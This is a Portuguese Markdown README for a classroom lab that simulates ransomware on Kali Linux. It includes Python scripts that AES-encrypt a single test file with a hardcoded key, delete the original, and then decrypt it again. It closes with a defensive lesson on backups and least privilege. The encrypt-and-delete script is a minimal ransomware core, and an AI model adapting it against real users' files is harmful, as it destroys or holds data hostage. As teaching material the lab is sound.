O texto já está convertido e formatado em **Markdown** no bloco abaixo. Você pode copiar o conteúdo diretamente para utilizar no seu arquivo `.md` (como um `README.md` do GitHub, por exemplo):

```markdown
# Laboratório: Criptografia e Descriptografia com AES (Simulação de Ransomware)

**Objetivo Principal:** Criar scripts Python para criptografar e descriptografar um arquivo de texto, utilizando a linguagem Python e o algoritmo de criptografia AES.

---

## Passo a Passo da Configuração

1. **Acessar o terminal** no Kali Linux;
2. Utilizar o comando `nano teste_ransom.txt` para criar o arquivo e abri-lo no editor **Nano (versão 8.7.1)**;
3. Insira um texto qualquer para preencher o arquivo;
4. Pressione `CTRL + O` para salvar a alteração e depois `CTRL + X` para finalizar o editor de texto e retornar ao terminal;
5. Criar o arquivo de descriptografia utilizando o comando `nano decrypter.py`;
6. Insira o seguinte script para importar as bibliotecas necessárias, definir as variáveis, a chave de descriptografia e restaurar o arquivo original:

```python
import os
import pyaes

## abrir o arquivo criptografado
file_name = "teste_ransom.txt.ransomwaretroll"
file = open(file_name, "rb")
file_data = file.read()
file.close()

## chave para descriptografia
key = b"testeransomwares"
aes = pyaes.AESModeOfOperationCTR(key)
decrypt_data = aes.decrypt(file_data)

## remover o arquivo criptografado
os.remove(file_name)

## criar o arquivo descriptografado
new_file = "teste_ransom.txt"
new_file = open(f'{new_file}', "wb")
new_file.write(decrypt_data)
new_file.close()

```

7. Após concluir o script do arquivo `decrypter.py`, pressione `CTRL + O` para salvar e `CTRL + X` para fechar o editor;
8. Criar o arquivo de criptografia utilizando o comando `nano encrypter.py`;
9. Insira o seguinte script para importar as bibliotecas, definir a chave e gerar o arquivo criptografado:

```python
import os
import pyaes

## abrir o arquivo a ser criptografado
file_name = "teste_ransom.txt"
file = open(file_name, "rb")
file_data = file.read()
file.close()

## remover o arquivo original
os.remove(file_name)

## chave de criptografia
key = b"testeransomwares"
aes = pyaes.AESModeOfOperationCTR(key)

## criptografar o arquivo
crypto_data = aes.encrypt(file_data)

## salvar o arquivo criptografado
new_file = file_name + ".ransomwaretroll"
new_file = open(f'{new_file}','wb')
new_file.write(crypto_data)
new_file.close()

```

10. Após concluir o script do arquivo `encrypter.py`, pressione `CTRL + O` para salvar e `CTRL + X` para sair.

---

## Execução e Testes

1. No terminal do Kali Linux, digite `ls` para listar os arquivos presentes no diretório;
2. Caso queira validar o conteúdo antes, abra o arquivo `teste_ransom.txt`;
3. Pressione `CTRL + X` se estiver visualizando pelo Nano para voltar ao terminal;
4. Execute o comando `python encrypter.py`. *(Nota: Pode apresentar o erro exemplificado na imagem `erro_1` do repositório)*;
5. **Causa do problema:** Foi identificado que o Kali Linux não possui a biblioteca `pyaes` instalada por padrão;
6. **Solução:** Execute o comando abaixo para atualizar os pacotes e instalar a biblioteca necessária *(conforme imagem `erro_2`)*:
```bash
sudo apt update && sudo apt install python3-pyaes -y

```


7. Após a finalização da instalação, execute o script de criptografia novamente:
```bash
python encrypter.py

```


8. O script rodará sem mensagens de erro. Ao executar o comando `ls`, você identificará que o arquivo original `teste_ransom.txt` sumiu, dando lugar ao arquivo criptografado `teste_ransom.txt.ransomwaretroll` *(conforme imagens `erro_3` e `erro_4`)*;
9. Para realizar a engenharia reversa do ataque (descriptografar), execute o segundo script:
```bash
python decrypter.py

```


10. Utilize o comando `ls` novamente para verificar que o arquivo `.ransomwaretroll` desapareceu, sendo substituído com sucesso pelo arquivo descriptografado original `teste_ransom.txt` *(conforme imagem `erro_5`)*.

---

## Conclusão

Este laboratório demonstra de forma prática como um atacante pode tomar o controle e sequestrar dados confidenciais de maneira relativamente simples, exigindo valores de resgate para restabelecer o acesso aos documentos afetados. O cenário reforça a importância crítica de implementar e manter mecanismos robustos de segurança defensiva, políticas de privilégio mínimo e rotinas de backup eficientes.

```

```
